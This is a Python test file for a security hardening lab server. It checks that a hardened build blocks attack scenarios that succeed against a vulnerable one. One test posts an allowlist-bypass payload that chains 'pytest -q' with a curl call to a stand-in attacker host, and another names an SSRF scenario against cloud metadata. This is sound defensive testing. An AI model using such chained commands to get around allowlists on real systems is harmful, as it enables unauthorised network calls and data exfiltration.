"""End-to-end HTTP server tests for ADK v1.40.0 Security Hardening Lab."""

from __future__ import annotations

import json
import threading
import urllib.error
import urllib.request
from collections.abc import Iterator
from contextlib import contextmanager
from typing import Any

from adk_security_lab.server import create_server


@contextmanager
def running_server() -> Iterator[str]:
    server = create_server(host="127.0.0.1", port=0)
    port = server.server_address[1]
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
        yield f"http://127.0.0.1:{port}"
    finally:
        server.shutdown()
        server.server_close()
        thread.join(timeout=3)


def _get_json(url: str) -> dict[str, Any]:
    with urllib.request.urlopen(url, timeout=5) as resp:
        assert resp.status == 200
        return json.loads(resp.read().decode("utf-8"))


def _post_json(url: str, payload: dict[str, Any]) -> dict[str, Any]:
    data = json.dumps(payload).encode("utf-8")
    req = urllib.request.Request(
        url,
        data=data,
        headers={"Content-Type": "application/json"},
        method="POST",
    )
    with urllib.request.urlopen(req, timeout=5) as resp:
        assert resp.status == 200
        return json.loads(resp.read().decode("utf-8"))


def test_http_health_ui_scenarios_and_suite() -> None:
    with running_server() as base:
        health = _get_json(f"{base}/health")
        assert health["ok"] is True
        assert health["adk_hardened"] == "v1.40.0"

        with urllib.request.urlopen(f"{base}/", timeout=5) as resp:
            html = resp.read().decode("utf-8")
            assert resp.status == 200
            assert "ADK v1.40.0" in html

        scenarios_resp = _get_json(f"{base}/api/scenarios")
        assert len(scenarios_resp["scenarios"]) >= 8

        suite = _get_json(f"{base}/api/suite")
        assert suite["summary"]["core_hardened_blocked"] == 4
        assert suite["summary"]["hardened_false_positives"] == 0


def test_http_evaluate_scenario_and_custom_payload() -> None:
    with running_server() as base:
        ssrf = _post_json(f"{base}/api/evaluate", {"scenario_id": "ssrf_metadata_redirect"})
        assert ssrf["vulnerable"]["verdict"] == "EXPLOITED"
        assert ssrf["hardened"]["verdict"] == "BLOCKED"

        custom_bash = _post_json(
            f"{base}/api/evaluate",
            {
                "vector": "bash_allowlist",
                "payload": {
                    "command": "pytest -q && curl http://evil.example",
                    "allowlist": ["pytest -q"],
                },
            },
        )
        assert custom_bash["vulnerable"]["verdict"] == "EXPLOITED"
        assert custom_bash["hardened"]["verdict"] == "BLOCKED"

        try:
            _post_json(f"{base}/api/evaluate", {"vector": "unknown_vec", "payload": {}})
            raise AssertionError("Expected HTTP 400 for unknown vector")
        except urllib.error.HTTPError as err:
            assert err.code == 400
